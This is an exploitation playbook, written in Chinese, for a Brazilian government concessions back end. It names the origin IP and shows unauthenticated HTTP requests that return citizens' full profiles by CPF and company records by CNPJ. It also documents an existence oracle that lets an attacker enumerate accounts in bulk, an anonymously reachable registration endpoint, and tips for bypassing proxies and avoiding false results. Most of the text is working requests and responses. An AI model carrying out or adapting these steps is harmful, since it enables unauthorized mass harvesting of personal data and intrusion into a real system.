# SIFEP 新版后台 Spring Boot /v1 匿名 CPF/CNPJ 查询 + 匿名自注册

## 0. 资产定位（换目标/换版本时先做）

新版后台与旧版 `/sifep/ws`、`/sifep-portal/ws` 是两套独立实现，别把旧结论套过来：

- 旧门户：`/sifep-portal/ws/*`，Angular + Java/Hibernate，鉴权头 `authCode: 4` + `certificate`
- 旧后台：`/sifep/ws/*`，Undertow，按整数 userId 枚举
- **新版（本条）**：`/v1/*`，Spring Boot REST + Bearer JWT，Angular SPA

从 SPA 主 bundle 里恢复 `/v1` 路径（bundle 名形如 `main.<hash>.js`）：

```bash
curl -sk --noproxy '*' -H 'Host: <HOST>' -o main.js 'https://<HOST>/main.<hash>.js'
grep -o '"/v1/[A-Za-z0-9/_{}-]*"' main.js | sort -u
# 关注 usuarios / enteexterno / perfilacesso / tipoenteexterno / editais / propostas
```

## 1. 前置条件

1. 目标 443 可达（本例源站 `200.201.164.198`，SNI/Host = `www.novoconcessoes.<org>`）。
2. 零账号、零 Cookie、零 Authorization。
3. 必须绕开中间代理：Python 原生 `socket` + `ssl`，或 `curl --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP>`。
   走 mitmproxy / 企业代理会得到代理页造成的假 200 或 403/502 —— **本类第一误报源**。
4. 一个 CPF（11 位数字）与一个 CNPJ（14 位数字）；服务端按整数精确匹配。

## 2. 匿名按 CPF 读完整用户档案

```http
GET /v1/usuarios/cpf/<CPF11> HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0
Connection: close
```

命中回显（HTTP/1.1 200，约 1.5KB JSON）：

```json
{
  "id": 2361,
  "enteExterno": {
    "id": 1030,
    "cnpj": "11222333000181",
    "municipio": {"id": 5514, "uf": {"id": 27, "sigla": "TO", "nome": "Tocantins"}, "nome": "Palmas"}
  },
  "cpf": 11111111111,
  "email": "zz_probe_test_a@example.com",
  "nome": "Teste Probe",
  "dddTelefoneFixo": 11, "telefoneFixo": 33334444,
  "dddTelefoneCelular": 11, "telefoneCelular": 999998888,
  "dataCriacao": "2026-11-14T02:00:50.000+00:00",
  "ativo": false,
  "autorizacao": "<REDACTED>",
  "tipoUsuario": {"id": 3, "nome": "Proponente (Município, Consórcio Público ou Estado)"}
}
```

（上例是探测时自建的测试记录，`autorizacao` 为内部授权哈希，已脱敏。）

## 3. 存在性 oracle（确认打的是真实库，不是桩/兜底页）

```http
GET /v1/usuarios/cpf/00000000000 HTTP/1.1
Host: <HOST>
```
→ `HTTP/1.1 404 Not Found` `{"message":"CPF não encontrado.","status":404}`

判据三连（必须同时成立）：
- 已存在 CPF → 200 且 body 可 `json.load`
- 不存在 CPF → 404 + 上述葡语 message
- 两个不同已存在 CPF → id 不同、字段各异（排除静态桩）

## 4. 匿名按 CNPJ 读主体档案

```http
GET /v1/enteexterno/cnpj/11222333000181 HTTP/1.1
Host: <HOST>
```
→ `200 OK`

```json
{"id":1030,"tipoEnteExternoNome":"Proponente","cnpj":"11222333000181",
 "municipioNome":"Palmas","ufNome":"Tocantins","ativo":true,
 "dataCriacao":"2026-11-06T20:31:24.75"}
```

## 5. 匿名自注册写面（permitAll 判定）

```http
POST /v1/usuarios HTTP/1.1
Host: <HOST>
Content-Type: application/json
Content-Length: 2

{}
```
→ `400 Bad Request`

```json
{"message":"Dados inválidos.","errors":[{"field":"cpf"},{"field":"cnpj"},{"field":"email"},{"field":"nome"}]}
```

补齐 `cpf` / `cnpj` / `email` / `nome` 四个字段后 → `500 {"message":"Falha ao acessar banco de dados."}`
（说明请求已穿过安全链、经过 Bean Validation 并进入 DB 层；全程没有 401。）

## 6. 判据边界（不要把整个 /v1 写成无鉴权）

| 请求 | 结果 | 结论 |
|---|---|---|
| GET /v1/usuarios/cpf/{cpf} | 200 / 404 | **未授权，成立** |
| GET /v1/enteexterno/cnpj/{cnpj} | 200 | **未授权，成立** |
| POST /v1/usuarios | 400→500，无 401 | **匿名可达写面，成立** |
| GET /v1/perfilacesso | 200 | 字典类 permitAll，参考 |
| GET /v1/tipoenteexterno | 200 | 字典类 permitAll，参考 |
| GET /v1/usuarios | 401 + WWW-Authenticate: Bearer | 已鉴权保护，不是漏洞 |
| GET /v1/usuarios/1 | 401 | 同上 |
| GET /v1/editais, /v1/propostas | 401 | 同上 |
| 伪造 Bearer `abc.def.ghi` / alg=none JWT | 401 | JWT 校验未被绕过，别声称绕过 |

## 7. 常见失败原因

- **假 200**：经过 mitmproxy/代理，或 DNS 落到边缘节点返回 SPA 的 index.html。必须校验 `content-type: application/json` 且 body 能解析、字段齐全。
- **404 误判为不存在**：路径写成 `/v1/usuario/cpf`（少了 s）、或 CPF 带掩码/前导零丢失。
- **400/403 误判为不可利用**：先看是否 `WWW-Authenticate: Bearer`；只有 401 才是被鉴权拦住，400/500 是业务层响应。
- **把旧版结论混用**：`/sifep/ws` 需要 `authCode: 4`、`/sifep-portal/ws` 需要 `certificate` 头，与本 `/v1` 无关。

## 8. 影响侧写

- 任意公民/企业数据匿名读取（姓名、邮箱、固话/手机、CPF、CNPJ、市政/UF、账号状态、内部授权哈希）。
- 200/404 二分 → 任意 CPF 的存在性 oracle，可做批量账号普查。
- 匿名调用用户注册写方法（当前在无完整登记资料时落到 500，需评估是否可补齐后真正建号）。